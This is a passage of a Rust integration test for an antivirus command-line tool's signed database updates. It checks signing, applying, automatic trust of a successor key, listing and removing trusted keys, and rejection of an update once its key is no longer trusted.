    let next_public_hex = next["public_key_hex"].as_str().unwrap().to_string();
    let next_private = PathBuf::from(next["private_key"].as_str().unwrap());

    let channel = dir.path().join("channel");
    fs::create_dir_all(&channel).unwrap();
    fs::write(channel.join("openav.sigdb"), update_database("v1", 1)).unwrap();

    let signed = run([
        "update",
        "sign",
        "--source",
        channel.to_str().unwrap(),
        "--private-key",
        first_private.to_str().unwrap(),
        "--version",
        "2026.07.01",
        "--next-key",
        next_public_hex.as_str(),
    ]);
    assert!(signed.status.success(), "stderr: {}", stderr(&signed));

    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let applied = run([
        "update",
        "apply",
        "--source",
        channel.to_str().unwrap(),
        "--public-key",
        first_public.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));
    assert_eq!(json(&applied)["next_public_key"], next_public_hex);

    // The successor key was stored automatically: sign with it and apply
    // without passing --public-key.
    fs::write(channel.join("openav.sigdb"), update_database("v2", 2)).unwrap();
    let signed = run([
        "update",
        "sign",
        "--source",
        channel.to_str().unwrap(),
        "--private-key",
        next_private.to_str().unwrap(),
        "--version",
        "2026.08.01",
    ]);
    assert!(signed.status.success(), "stderr: {}", stderr(&signed));

    let applied = run([
        "update",
        "apply",
        "--source",
        channel.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));
    assert_eq!(json(&applied)["version"], "2026.08.01");

    let listed = json(&run([
        "update",
        "trust",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert_eq!(listed["keys"][0]["key"], next_public_hex);

    let removed = run([
        "update",
        "trust",
        "remove",
        next_public_hex.as_str(),
        "--data-dir",
        data_arg,
    ]);
    assert!(removed.status.success(), "stderr: {}", stderr(&removed));

    let rejected = run([
        "update",
        "apply",
        "--source",
        channel.to_str().unwrap(),
        "--data-dir",
        data_arg,
    ]);
    assert_eq!(rejected.status.code(), Some(2));
    assert!(stderr(&rejected).contains("signature"));
}
